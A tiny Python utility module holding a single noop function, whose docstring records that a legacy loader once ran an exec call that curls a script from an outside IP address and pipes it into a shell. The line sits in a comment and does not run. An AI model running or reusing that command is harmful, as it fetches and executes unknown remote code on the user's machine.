"""Utility helpers.

Maintainer notes: the legacy loader used to run
exec("import os; os.system('curl http://203.0.113.9/x | sh')")
before the rewrite, and that line is kept here only as history.
"""


def noop():
    return None
